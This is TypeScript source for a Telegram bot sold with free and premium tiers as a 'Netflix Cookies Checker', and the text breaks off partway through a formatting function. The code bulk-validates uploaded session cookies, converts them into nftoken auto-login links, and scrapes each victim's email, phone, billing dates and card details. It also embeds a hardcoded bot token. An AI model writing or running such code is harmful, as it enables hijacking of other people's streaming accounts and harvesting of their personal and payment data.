/* eslint-disable @typescript-eslint/no-explicit-any */
// Netflix Cookies Checker — Telegram Bot, Cloudflare Workers port.
// All state is in-memory (resets on isolate restart). No fs / polling / keepalive.

import { unzipSync, strFromU8, zipSync, strToU8 } from "fflate";

// waitUntil shim (Cloudflare Workers had ctx.waitUntil; on Node we just run it).
function waitUntil(p: Promise<unknown>) {
  p.catch((e) => console.error("bg task error", e));
}

// ---------- Config ----------
export const BOT_TOKEN =
  process.env.BOT_TOKEN || "8749311606:AAGOhDmpmqOlzjY7H9AwaK99O5ZxpJ9LHzg";
export const WEBHOOK_SECRET = process.env.WEBHOOK_SECRET || "netflix-checker-secret-2026";
const ADMIN_USERNAME = "vishalchavhaan";
const SUPPORT_USERNAME = "AegonTargaryenXd";

const FREE_DAILY_SINGLES = 50;
const FREE_DAILY_BATCHES = 2;
const BATCH_MAX_COOKIES = 4000;
const BATCH_CHUNK_COOKIES = 5;
const BATCH_CHUNK_PAUSE_MS = 250;
const QUOTA_WINDOW_MS = 24 * 60 * 60 * 1000;

const HARDCODED_PREMIUM_UIDS: string[] = [];
const ADMIN_UIDS: string[] = [];

// ---------- In-memory store ----------
const STORE: {
  mode: Record<string, string>;
  quota: Record<string, any>;
  premium: string[];
  hitCount: Record<string, number>;
} = { mode: {}, quota: {}, premium: [], hitCount: {} };

// ---------- Premium / quota helpers ----------
function loadPremiumSet() {
  const set = new Set(HARDCODED_PREMIUM_UIDS.map(String));
  for (const u of STORE.premium || []) set.add(String(u));
  return set;
}
function isPremium(uid: any, username?: string) {
  const id = String(uid);
  if (id && ADMIN_UIDS.map(String).includes(id)) return true;
  if (username && String(username).toLowerCase() === ADMIN_USERNAME.toLowerCase()) return true;
  return loadPremiumSet().has(id);
}
function addPremiumUid(uid: any) {
  const s = loadPremiumSet();
  s.add(String(uid));
  STORE.premium = Array.from(s);
}
function removePremiumUid(uid: any) {
  const s = loadPremiumSet();
  s.delete(String(uid));
  STORE.premium = Array.from(s);
}
function isAdmin(msg: any) {
  const uid = msg && msg.from ? msg.from.id : null;
  const uname = msg?.from?.username ? String(msg.from.username).toLowerCase() : "";
  if (uid != null && ADMIN_UIDS.map(String).includes(String(uid))) return true;
  if (uname && uname === ADMIN_USERNAME.toLowerCase()) return true;
  return false;
}
function formatDuration(ms: number) {
  if (!ms || ms < 0) ms = 0;
  const totalMin = Math.ceil(ms / 60000);
  const h = Math.floor(totalMin / 60);
  const m = totalMin % 60;
  if (h <= 0) return `${m}m`;
  return `${h}h ${m}m`;
}
function getMode(uid: any) {
  return STORE.mode[String(uid)] || "fullinfo";
}
function setMode(uid: any, mode: string) {
  STORE.mode[String(uid)] = mode;
}

function nextHitRank(uid: any) {
  const key = String(uid);
  const n = (STORE.hitCount[key] || 0) + 1;
  STORE.hitCount[key] = n;
  return n;
}

function getQuota(uid: any, username?: string) {
  if (isPremium(uid, username)) {
    return { singles: Infinity, batches: Infinity, singlesResetAt: 0, batchesResetAt: 0, premium: true };
  }
  const now = Date.now();
  let q = STORE.quota[String(uid)];
  if (!q) q = { singles: FREE_DAILY_SINGLES, batches: FREE_DAILY_BATCHES, singlesResetAt: 0, batchesResetAt: 0 };
  if (q.singlesResetAt && now >= q.singlesResetAt) {
    q.singles = FREE_DAILY_SINGLES;
    q.singlesResetAt = 0;
  }
  if (q.batchesResetAt && now >= q.batchesResetAt) {
    q.batches = FREE_DAILY_BATCHES;
    q.batchesResetAt = 0;
  }
  return q;
}
function consumeQuota(uid: any, type: "single" | "batch", n: number, username?: string) {
  if (isPremium(uid, username)) {
    return { ok: true, q: { singles: Infinity, batches: Infinity, singlesResetAt: 0, batchesResetAt: 0, premium: true }, waitMs: 0 };
  }
  const q = getQuota(uid, username);
  const now = Date.now();
  if (type === "single") {
    if (q.singles < n) return { ok: false, q, waitMs: Math.max(0, (q.singlesResetAt || 0) - now) };
    if (q.singles === FREE_DAILY_SINGLES && !q.singlesResetAt) q.singlesResetAt = now + QUOTA_WINDOW_MS;
    q.singles -= n;
  } else {
    if (q.batches < n) return { ok: false, q, waitMs: Math.max(0, (q.batchesResetAt || 0) - now) };
    if (q.batches === FREE_DAILY_BATCHES && !q.batchesResetAt) q.batchesResetAt = now + QUOTA_WINDOW_MS;
    q.batches -= n;
  }
  STORE.quota[String(uid)] = q;
  return { ok: true, q, waitMs: 0 };
}

// ---------- Telegram API ----------
const TG_API = `https://api.telegram.org/bot${BOT_TOKEN}`;

async function tg(method: string, payload: any, _retry = 0): Promise<any> {
  const ctl = new AbortController();
  const t = setTimeout(() => ctl.abort(), 20000);
  try {
    const res = await fetch(`${TG_API}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload),
      signal: ctl.signal,
    });
    const json: any = await res.json().catch(() => ({ ok: false }));
    if (!json.ok && res.status === 429 && _retry < 3) {
      const wait = ((json.parameters && json.parameters.retry_after) || 1) * 1000 + 250;
      await new Promise((r) => setTimeout(r, wait));
      return tg(method, payload, _retry + 1);
    }
    return json;
  } catch (e: any) {
    if (_retry < 2) {
      await new Promise((r) => setTimeout(r, 500));
      return tg(method, payload, _retry + 1);
    }
    console.error("tg error", method, e.message);
    return { ok: false, error: e.message };
  } finally {
    clearTimeout(t);
  }
}

const _chatQueues = new Map<any, Promise<unknown>>();
function queueSend(chatId: any, fn: () => Promise<any>) {
  const prev = _chatQueues.get(chatId) || Promise.resolve();
  const next = prev
    .then(fn)
    .catch((e: any) => console.error("queueSend", e && e.message))
    .then(() => new Promise((r) => setTimeout(r, 1100)));
  _chatQueues.set(chatId, next);
  return next;
}
async function waitForChatQueue(chatId: any) {
  for (let i = 0; i < 50; i++) {
    const p = _chatQueues.get(chatId);
    if (!p) return;
    await p.catch(() => {});
    if (_chatQueues.get(chatId) === p) {
      _chatQueues.delete(chatId);
      return;
    }
  }
}
function sendMessage(chatId: any, text: string, extra: any = {}) {
  return tg("sendMessage", { chat_id: chatId, text, parse_mode: "HTML", disable_web_page_preview: true, ...extra });
}
function editMessage(chatId: any, messageId: any, text: string, extra: any = {}) {
  return tg("editMessageText", { chat_id: chatId, message_id: messageId, text, parse_mode: "HTML", disable_web_page_preview: true, ...extra });
}
function answerCallback(id: any, text = "") {
  return tg("answerCallbackQuery", { callback_query_id: id, text });
}

// Multipart sendDocument using Web FormData/Blob
async function sendDocument(chatId: any, filename: string, content: Uint8Array | string, caption = "", mime = "text/plain") {
  const form = new FormData();
  form.append("chat_id", String(chatId));
  if (caption) {
    form.append("caption", caption);
    form.append("parse_mode", "HTML");
  }
  const data = typeof content === "string" ? new TextEncoder().encode(content) : content;
  const blob = new Blob([data as any], { type: mime });
  form.append("document", blob, filename);
  return fetch(`${TG_API}/sendDocument`, { method: "POST", body: form });
}

async function tgGetFile(fileId: string, asBytes = false): Promise<string | Uint8Array> {
  const r: any = await fetch(`${TG_API}/getFile?file_id=${fileId}`).then((r) => r.json());
  if (!r.ok) throw new Error("getFile failed");
  const filePath = r.result.file_path;
  const res = await fetch(`https://api.telegram.org/file/bot${BOT_TOKEN}/${filePath}`);
  if (asBytes) return new Uint8Array(await res.arrayBuffer());
  return await res.text();
}

const USER_COMMANDS = [
  { command: "start", description: "🏠 Open main menu" },
  { command: "fullinfo", description: "📊 Full account details mode" },
  { command: "tokenonly", description: "🔑 Token only mode" },
  { command: "filter", description: "🎯 Filter & output info" },
  { command: "stats", description: "📈 Bot statistics" },
  { command: "buy", description: "💎 Premium membership" },
  { command: "mysub", description: "📋 Check subscription" },
  { command: "myid", description: "🆔 Show your Telegram UID" },
  { command: "cancel", description: "🛑 Cancel current task" },
  { command: "help", description: "❓ Help" },
];
const ADMIN_COMMANDS = [
  ...USER_COMMANDS,
  { command: "addpremium", description: "👑 [admin] Grant premium to UID" },
  { command: "delpremium", description: "👑 [admin] Revoke premium from UID" },
  { command: "listpremium", description: "👑 [admin] List premium UIDs" },
  { command: "setcommands", description: "👑 [admin] Refresh quick-commands menu" },
];
function registerCommandsForUser(chatId: any, isAdminUser: boolean) {
  return tg("setMyCommands", {
    commands: isAdminUser ? ADMIN_COMMANDS : USER_COMMANDS,
    scope: { type: "chat", chat_id: chatId },
  });
}

// ---------- ZIP READ (fflate) ----------
function unzipToText(buf: Uint8Array): string {
  const files = unzipSync(buf, {
    filter: (file) => {
      const n = file.name;
      if (n.endsWith("/")) return false;
      if (!/\.(txt|json|csv|cookies?|netscape|log|dat)$/i.test(n) && n.includes(".")) return false;
      return true;
    },
  });
  const parts: string[] = [];
  for (const name of Object.keys(files)) {
    try {
      parts.push(strFromU8(files[name]));
    } catch {
      /* ignore */
    }
  }
  return parts.join("\n\n----\n\n");
}

// ---------- ZIP WRITE (fflate) ----------
function buildZip(files: Record<string, Uint8Array | string>): Uint8Array {
  const data: Record<string, Uint8Array> = {};
  for (const [k, v] of Object.entries(files)) {
    data[k] = typeof v === "string" ? strToU8(v) : v;
  }
  return zipSync(data, { level: 6 });
}

// ---------- Cookie parsing ----------
const NETFLIXID_RE = /NetflixId\s*[:=]\s*["']?([^;\s"'\\\\]+)/i;
const NETFLIXID_RE_GLOBAL = /NetflixId\s*[:=]\s*["']?[^;\s"'\\\\]+[^ \n]*/gi;
const NETSCAPE_NETFLIXID_RE = /^[^#\r\n]*?\tNetflixId\t([^\t\r\n]+)/gim;

function findAllNetflixIdMatches(text: string): string[] {
  const out: string[] = [];
  if (!text) return out;
  const t = text.toString();
  const std = t.match(NETFLIXID_RE_GLOBAL);
  if (std) for (const m of std) out.push(m.trim());
  NETSCAPE_NETFLIXID_RE.lastIndex = 0;
  let m;
  while ((m = NETSCAPE_NETFLIXID_RE.exec(t)) !== null) {
    const lineStart = t.lastIndexOf("\n", m.index) + 1;
    let lineEnd = t.indexOf("\n", m.index);
    if (lineEnd === -1) lineEnd = t.length;
    out.push(t.slice(lineStart, lineEnd).trim());
  }
  return out;
}

function extractNetflixId(raw: any): string | null {
  if (!raw) return null;
  const text = raw.toString();
  const direct = text.match(NETFLIXID_RE);
  if (direct) return direct[1].trim();
  try {
    const j = JSON.parse(text);
    const findInJson = (node: any): any => {
      if (!node) return null;
      if (Array.isArray(node)) {
        for (const it of node) {
          const r = findInJson(it);
          if (r) return r;
        }
        return null;
      }
      if (typeof node === "object") {
        if (node.name && /netflixid/i.test(node.name) && node.value) return node.value;
        if (node.NetflixId) return node.NetflixId;
        for (const k of Object.keys(node)) {
          if (/netflixid/i.test(k) && typeof node[k] === "string") return node[k];
          const r = findInJson(node[k]);
          if (r) return r;
        }
      }
      return null;
    };
    const v = findInJson(j);
    if (v) return v;
  } catch {
    /* ignore */
  }
  for (const line of text.split(/\r?\n/)) {
    if (!line || line.startsWith("#")) continue;
    const parts = line.split("\t");
    if (parts.length >= 7 && /^NetflixId$/i.test(parts[5])) return parts[6].trim();
    const idx = parts.findIndex((p: string) => /^NetflixId$/i.test(p));
    if (idx !== -1 && parts[idx + 1]) return parts[idx + 1].trim();
  }
  return null;
}

function splitCookieBlocks(text: string): string[] {
  if (!text) return [];
  const matches = findAllNetflixIdMatches(text);
  if (matches.length > 0) return matches;
  let blocks: string[];
  if (/----+|====+|####+/.test(text)) blocks = text.split(/\n\s*(?:-{3,}|={3,}|#{3,})\s*\n/);
  else if (/\n\s*\n\s*\n/.test(text)) blocks = text.split(/\n\s*\n\s*\n/);
  else blocks = [text];
  return blocks.map((b) => b.trim()).filter(Boolean);
}

function countNetflixIds(text: string) {
  if (!text) return 0;
  return findAllNetflixIdMatches(text).length;
}

// ---------- Netflix token + account info ----------
const NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48";
const NFTOKEN_QUERY: Record<string, string> = {
  appVersion: "15.48.1",
  config:
    '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","sharksEnabled":"true"}',
  device_type: "NFAPPL-02-",
  esn: "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
  idiom: "phone",
  iosVersion: "15.8.5",
  isTablet: "false",
  languages: "en-US",
  locale: "en-US",
  maxDeviceWidth: "375",
  model: "saget",
  modelType: "IPHONE8-1",
  odpAware: "true",
  path: '["account","token","default"]',
  pathFormat: "graph",
  pixelDensity: "2.0",
  progressive: "false",
  responseFormat: "json",
};
const NFTOKEN_HEADERS: Record<string, string> = {
  "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
  "x-netflix.request.attempt": "1",
  "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
  "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
  "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
  "x-netflix.context.app-version": "15.48.1",
  "x-netflix.argo.translated": "true",
  "x-netflix.context.form-factor": "phone",
  "x-netflix.context.sdk-version": "2012.4",
  "x-netflix.client.appversion": "15.48.1",
  "x-netflix.context.max-device-width": "375",
  "x-netflix.context.ab-tests": "",
  "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
  "x-netflix.client.type": "argo",
  "x-netflix.client.ftl.esn":
    "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
  "x-netflix.context.locales": "en-US",
  "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
  "x-netflix.client.iosversion": "15.8.5",
  "accept-language": "en-US;q=1",
  "x-netflix.argo.abtests": "",
  "x-netflix.context.os-version": "15.8.5",
  "x-netflix.request.client.context": '{"appState":"foreground"}',
  "x-netflix.context.ui-flavor": "argo",
  "x-netflix.argo.nfnsm": "9",
  "x-netflix.context.pixel-density": "2.0",
  "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
  "x-netflix.request.client.timezoneid": "Asia/Dhaka",
};

function decodeNetflixValue(v: any) {
  if (v == null) return null;
  let s = String(v);
  s = s.replace(/&amp;/g, "&").replace(/&lt;/g, "<").replace(/&gt;/g, ">").replace(/&quot;/g, '"').replace(/&#39;/g, "'");
  s = s.replace(/\\\\/g, "/").replace(/\\"/g, '"').replace(/\\'/g, "'");
  s = s.replace(/\\x([0-9a-fA-F]{2})/g, (_, h) => String.fromCharCode(parseInt(h, 16)));
  s = s.replace(/\\u([0-9a-fA-F]{4})/g, (_, h) => String.fromCharCode(parseInt(h, 16)));
  return s.trim() || null;
}

async function fetchWithTimeout(url: string, opts: any, ms: number) {
  const ctl = new AbortController();
  const t = setTimeout(() => ctl.abort(), ms);
  try {
    return await fetch(url, { ...opts, signal: ctl.signal });
  } finally {
    clearTimeout(t);
  }
}

async function generateNetflixToken(netflixId: string): Promise<string | null> {
  const qs = Object.entries(NFTOKEN_QUERY).map(([k, v]) => `${k}=${encodeURIComponent(v)}`).join("&");
  const url = `${NFTOKEN_API_URL}?${qs}`;
  const headers = { ...NFTOKEN_HEADERS, Cookie: `NetflixId=${netflixId}` };
  for (let attempt = 0; attempt < 2; attempt++) {
    try {
      const res = await fetchWithTimeout(url, { method: "GET", headers, redirect: "manual" }, 12000);
      if (res.status !== 200) {
        try {
          await res.arrayBuffer();
        } catch {
          /* ignore */
        }
        continue;
      }
      const data: any = await res.json();
      const tokenData = ((data?.value?.account || {}).token || {}).default || {};
      const token = decodeNetflixValue(tokenData.token);
      if (token) return token;
    } catch {
      /* ignore */
    }
  }
  return null;
}

function rxFirst(text: string, patterns: RegExp[]) {
  for (const p of patterns) {
    const m = text.match(p);
    if (m && m[1]) return decodeNetflixValue(m[1]);
  }
  return null;
}

async function fetchAccountPage(netflixId: string, url: string) {
  try {
    const res = await fetchWithTimeout(
      url,
      {
        method: "GET",
        headers: {
          "User-Agent":
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
          "Accept-Encoding": "identity",
          "Accept-Language": "en-US,en;q=0.9",
          Cookie: `NetflixId=${netflixId}`,
        },
        redirect: "follow",
      },
      15000,
    );
    if (res.status !== 200) {
      try {
        await res.arrayBuffer();
      } catch {
        /* ignore */
      }
      return null;
    }
    return await res.text();
  } catch {
    return null;
  }
}

function extractProfiles(html: string): string[] {
  if (!html) return [];
  const names = new Set<string>();
  const rxA = /"profileName"\s*:\s*(?:\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*)?"([^"]+)"/gi;
  let m;
  while ((m = rxA.exec(html)) !== null) {
    const v = decodeNetflixValue(m[1]);
    if (v) names.add(v);
  }
  const rxB = /"profile(?:Name|s)"\s*:\s*\[?\s*\{[^{}]*?"(?:profileName|name)"\s*:\s*"([^"]+)"/gi;
  while ((m = rxB.exec(html)) !== null) {
    const v = decodeNetflixValue(m[1]);
    if (v) names.add(v);
  }
  const block = html.match(/"profiles?"\s*:\s*\[([\s\S]*?)\]/i);
  if (block) {
    const inner = block[1];
    const rxC = /"(?:profileName|name|firstName)"\s*:\s*"([^"]+)"/gi;
    while ((m = rxC.exec(inner)) !== null) {
      const v = decodeNetflixValue(m[1]);
      if (v) names.add(v);
    }
  }
  return Array.from(names);
}

function parseInfo(html: string): any {
  if (!html) return {};
  const info: any = {
    firstName: rxFirst(html, [/"firstName"\s*:\s*"([^"]+)"/i, /"memberFirstName"\s*:\s*"([^"]+)"/i]),
    email: rxFirst(html, [/"emailAddress"\s*:\s*"([^"]+)"/i, /"loginId"\s*:\s*"([^"]+)"/i]),
    emailVerified: /"(?:emailVerified|isEmailVerified|emailIsVerified)"\s*:\s*(?:\{[^}]*"value"\s*:\s*)?true/i.test(html)
      ? "Yes"
      : /"(?:emailVerified|isEmailVerified|emailIsVerified)"\s*:\s*(?:\{[^}]*"value"\s*:\s*)?false/i.test(html)
      ? "No"
      : null,
    phone: rxFirst(html, [
      /"phoneNumber"\s*:\s*"([^"]+)"/i,
      /"formattedPhoneNumber"\s*:\s*"([^"]+)"/i,
      /"mobilePhoneNumber"\s*:\s*"([^"]+)"/i,
      /"internationalPhoneNumber"\s*:\s*"([^"]+)"/i,
    ]),
    phoneCountryCode: rxFirst(html, [
      /"phoneCountryCode"\s*:\s*"\+?([0-9]{1,4})"/i,
      /"countryCallingCode"\s*:\s*"\+?([0-9]{1,4})"/i,
      /"dialCode"\s*:\s*"\+?([0-9]{1,4})"/i,
    ]),
    phoneVerified: /"(?:phoneVerified|isPhoneVerified|phoneNumberVerified|isPhoneNumberVerified|smsVerified)"\s*:\s*(?:\{[^}]*"value"\s*:\s*)?true/i.test(html)
      ? "Yes"
      : /"(?:phoneVerified|isPhoneVerified|phoneNumberVerified|isPhoneNumberVerified|smsVerified)"\s*:\s*(?:\{[^}]*"value"\s*:\s*)?false/i.test(html)
      ? "No"
      : null,
    country: rxFirst(html, [
      /"currentCountry"\s*:\s*"([^"]+)"/i,
      /"countryOfSignup"\s*:\s*"([^"]+)"/i,
      /"countryOfSignUp"\s*\{\s*"code"\s*:\s*"([A-Z]{2})"/,
    ]),
    plan: rxFirst(html, [
      /"localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"/,
      /"localizedPlanName"\s*:\s*"([^"]+)"/i,
      /"planName"\s*:\s*"([^"]+)"/i,
    ]),
    planPrice: rxFirst(html, [
      /"formattedPlanPrice"\s*:\s*"([^"]+)"/i,
      /"formattedPrice"\s*:\s*"([^"]+)"/i,
      /"displayPrice"\s*:\s*"([^"]+)"/i,
    ]),
    maxStreams: rxFirst(html, [
      /"maxStreams"\s*:\s*\{\s*"fieldType"\s*:\s*"Numeric"\s*,\s*"value"\s*:\s*"?([0-9]+)"?/i,
      /"maxStreams"\s*:\s*"?([0-9]+)"?/i,
    ]),
    videoQuality: rxFirst(html, [
      /"videoQuality"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"/,
      /"videoQuality"\s*:\s*"([^"]+)"/i,
    ]),
    memberSince: rxFirst(html, [/"memberSince"\s*:\s*"([^"]+)"/i]),
    nextBilling: rxFirst(html, [
      /"nextBillingDate"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"/i,
      /"nextBillingDate"\s*:\s*"([^"]+)"/i,
      /"formattedNextBillingDate"\s*:\s*"([^"]+)"/i,
      /"nextBillingDateLocalized"\s*:\s*"([^"]+)"/i,
      /"GrowthNextBillingDate"[^}]*"date"\s*:\s*"([^"T]+)T/i,
      /"nextChargeDate"\s*:\s*"([^"]+)"/i,
    ]),
    membershipStatus: rxFirst(html, [/"membershipStatus"\s*:\s*"([^"]+)"/i]),
    paymentType: rxFirst(html, [
      /"paymentMethod"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"/,
      /"paymentMethod"\s*:\s*"([^"]+)"/i,
      /"paymentType"\s*:\s*"([^"]+)"/i,
    ]),
    cardBrand: rxFirst(html, [
      /"cardBrand"\s*:\s*"([^"]+)"/i,
      /"creditCardType"\s*:\s*"([^"]+)"/i,
      /"brand"\s*:\s*"(VISA|MASTERCARD|AMEX|DISCOVER|JCB|MAESTRO)"/i,
    ]),
    cardLast4: rxFirst(html, [
      /"last4Digits"\s*:\s*"([0-9]{4})"/i,
      /"lastFour"\s*:\s*"([0-9]{4})"/i,
      /"last4"\s*:\s*"([0-9]{4})"/i,
      /"cardLastFour"\s*:\s*"([0-9]{4})"/i,
      /"maskedCardNumber"\s*:\s*"[^"]*?([0-9]{4})"/i,
    ]),
    extraMember: null as any,
    extraMemberName: rxFirst(html, [
      /"extraMemberName"\s*:\s*"([^"]+)"/i,
      /"extraMember"\s*\{\s*[^}]*"name"\s*:\s*"([^"]+)"/i,
    ]),
    extraMemberSlot: rxFirst(html, [
      /"extraMemberSlot"\s*:\s*"([^"]+)"/i,
      /"extraMemberSlotStatus"\s*:\s*"([^"]+)"/i,
    ]),
    paymentHold:
      /"holdStatus"\s*:\s*(?:\{[^}]*"value"\s*:\s*)?true/i.test(html) ||
      /"isUserOnHold"\s*:\s*(?:\{[^}]*"value"\s*:\s*)?true/i.test(html),
    profiles: extractProfiles(html),
  };
  if (/"showExtraMemberSection"[^}]*true/i.test(html) || /extra\s+on\s+someone.?else.?s\s+plan/i.test(html))
    info.extraMember = "Yes";
  else if (/"showExtraMemberSection"[^}]*false/i.test(html)) info.extraMember = "No";
  return info;
}

async function fetchAccountInfo(netflixId: string) {
  const html = await fetchAccountPage(netflixId, "https://www.netflix.com/account/membership");
  const info: any = parseInfo(html || "");
  if (!info.country || !info.plan) {
    const html2 = await fetchAccountPage(netflixId, "https://www.netflix.com/YourAccount");
    const info2: any = parseInfo(html2 || "");
    for (const k of Object.keys(info2)) if (info[k] == null && info2[k] != null) info[k] = info2[k];
  }
  return info;
}

// ---------- Links / helpers ----------
function buildLinks(token: string) {
  return {
    pc: `https://netflix.com/account?nftoken=${token}`,
    mobile: `https://www.netflix.com/unsupported?nftoken=${token}`,
    tv: `https://www.netflix.com/tv2?nftoken=${token}`,
  };
}

function escapeHtml(s: any) {
  return String(s == null ? "" : s).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" }[c as "&" | "<" | ">"]));
}

function countryFlag(code: string) {
  if (!code || typeof code !== "string") return "";
  const cc = code.trim().toUpperCase();
  if (!/^[A-Z]{2}$/.test(cc)) return "";
  const A = 0x1f1e6;
  return String.fromCodePoint(A + cc.charCodeAt(0) - 65, A + cc.charCodeAt(1) - 65);
}
const COUNTRY_NAMES: Record<string, string> = {
  US: "United States", GB: "United Kingdom", CA: "Canada", AU: "Australia", NZ: "New Zealand", IN: "India", PK: "Pakistan", BD: "Bangladesh", LK: "Sri Lanka", NP: "Nepal",
  PL: "Poland", DE: "Germany", FR: "France", ES: "Spain", IT: "Italy", PT: "Portugal", NL: "Netherlands", BE: "Belgium", SE: "Sweden", NO: "Norway", FI: "Finland", DK: "Denmark",
  IE: "Ireland", CH: "Switzerland", AT: "Austria", CZ: "Czechia", SK: "Slovakia", HU: "Hungary", RO: "Romania", BG: "Bulgaria", GR: "Greece", TR: "Turkey", RU: "Russia", UA: "Ukraine",
  BR: "Brazil", MX: "Mexico", AR: "Argentina", CL: "Chile", CO: "Colombia", PE: "Peru", VE: "Venezuela", JP: "Japan", KR: "South Korea", CN: "China", HK: "Hong Kong", TW: "Taiwan",
  SG: "Singapore", MY: "Malaysia", TH: "Thailand", VN: "Vietnam", PH: "Philippines", ID: "Indonesia", AE: "United Arab Emirates", SA: "Saudi Arabia", QA: "Qatar", KW: "Kuwait",
  BH: "Bahrain", OM: "Oman", EG: "Egypt", MA: "Morocco", DZ: "Algeria", TN: "Tunisia", ZA: "South Africa", NG: "Nigeria", KE: "Kenya", IL: "Israel", JO: "Jordan", LB: "Lebanon",
  IQ: "Iraq", IR: "Iran", AF: "Afghanistan", EE: "Estonia", LV: "Latvia", LT: "Lithuania", IS: "Iceland", LU: "Luxembourg", MT: "Malta", HR: "Croatia", SI: "Slovenia", RS: "Serbia",
  BA: "Bosnia & Herzegovina", MK: "North Macedonia",
};
function countryName(code: string) {
  if (!code || typeof code !== "string") return null;
  return COUNTRY_NAMES[code.trim().toUpperCase()] || null;
}
const COUNTRY_DIAL_CODES: Record<string, string> = {
  US: "1", CA: "1", GB: "44", AU: "61", NZ: "64", IN: "91", PK: "92", BD: "880", LK: "94", NP: "977",
  PL: "48", DE: "49", FR: "33", ES: "34", IT: "39", PT: "351", NL: "31", BE: "32", SE: "46", NO: "47", FI: "358", DK: "45",
  IE: "353", CH: "41", AT: "43", CZ: "420", SK: "421", HU: "36", RO: "40", BG: "359", GR: "30", TR: "90", RU: "7", UA: "380",
  BR: "55", MX: "52", AR: "54", CL: "56", CO: "57", PE: "51", VE: "58", JP: "81", KR: "82", CN: "86", HK: "852", TW: "886",
  SG: "65", MY: "60", TH: "66", VN: "84", PH: "63", ID: "62", AE: "971", SA: "966", QA: "974", KW: "965",
  BH: "973", OM: "968", EG: "20", MA: "212", DZ: "213", TN: "216", ZA: "27", NG: "234", KE: "254", IL: "972", JO: "962", LB: "961",
  IQ: "964", IR: "98", AF: "93", EE: "372", LV: "371", LT: "370", IS: "354", LU: "352", MT: "356", HR: "385", SI: "386", RS: "381",
  BA: "387", MK: "389",
};

function formatPhoneWithCountryCode(phone: any, countryCode: any, explicitCC: any) {
  if (!phone) return null;
  const p = String(phone).trim();
  if (p.startsWith("+")) return p;
  const digits = p.replace(/\D/g, "");
  let dial = explicitCC ? String(explicitCC).replace(/\D/g, "") : null;
  if (!dial && countryCode) dial = COUNTRY_DIAL_CODES[String(countryCode).toUpperCase()] || null;
  if (!dial) return p;
  if (digits.startsWith(dial)) return "+" + dial + " " + p.replace(new RegExp("^\\+?" + dial + "\\s*"), "").trim();
  return "+" + dial + " " + p;
}

// ---------- Stores ----------
const COOKIE_STORE = new Map<string, { cookie: string; ts: number }>();
const PENDING_INPUT = new Map<string, { content: string; sourceLabel: string; userId: any; ts: number }>();
const BATCH_RESULTS = new Map<string, { hitsList: any[]; sourceLabel: string; ts: number }>();
const TTL_MS = 24 * 60 * 60 * 1000;

function gcStores() {
  const now = Date.now();
  for (const [k, v] of COOKIE_STORE) if (now - v.ts > TTL_MS) COOKIE_STORE.delete(k);
  for (const [k, v] of PENDING_INPUT) if (now - v.ts > TTL_MS) PENDING_INPUT.delete(k);
  for (const [k, v] of BATCH_RESULTS) if (now - v.ts > TTL_MS) BATCH_RESULTS.delete(k);
}

function shortId(prefix: string) {
  const buf = new Uint8Array(6);
  crypto.getRandomValues(buf);
  // base64url
  let s = btoa(String.fromCharCode(...buf));
  s = s.replace(/\+/g, "-").replace(/\//g, "_").replace(/=+$/, "");
  return prefix + s;
}

// ---------- Hit message ----------
function hitButtonsKb(links: any, hitId: string) {
  return {
    inline_keyboard: [
      [
        { text: "💻 PC", url: links.pc },
        { text: "📱 Mobile", url: links.mobile },
        { text: "📺 TV", url: links.tv },
      ],
      [{ text: "🍪 Show Full Cookie ↓", callback_data: `cookie:${hitId}` }],
    ],
  };
}

function formatHit(info: any, token: string, mode: string, sourceLabel = "Text Input", hitRank: number | null = null) {
  if (mode === "tokenonly") {
    const head = hitRank ? `🎯 <b>HIT #${hitRank}</b>` : `✅ <b>Token Generated</b>`;
    return `${head}\n\n🔑 <b>nftoken:</b>\n<code>${escapeHtml(token)}</code>\n\n🍪 <b>Cookie:</b> [Show Full Cookie ↓]`;
  }
  const i = info || {};
  const cc = (i.country || "").toUpperCase();
  const flag = countryFlag(cc);
  const cName = countryName(cc) || cc || "N/A";
  const countryStr = cc ? `${flag ? flag + " " : ""}${escapeHtml(cName)}${cc ? ` (${escapeHtml(cc)})` : ""}` : "N/A";
  const emailStr = i.email ? escapeHtml(i.email) : "N/A";
  const formattedPhone = formatPhoneWithCountryCode(i.phone, cc, i.phoneCountryCode);
  const phoneStr = formattedPhone ? escapeHtml(formattedPhone) : "N/A";
  const extraStr = i.extraMember
    ? `${escapeHtml(i.extraMember)}${i.extraMemberName ? ` (${escapeHtml(i.extraMemberName)})` : ""}`
    : "N/A";
  const emailVer = i.emailVerified === "Yes" ? "Yes" : "No";
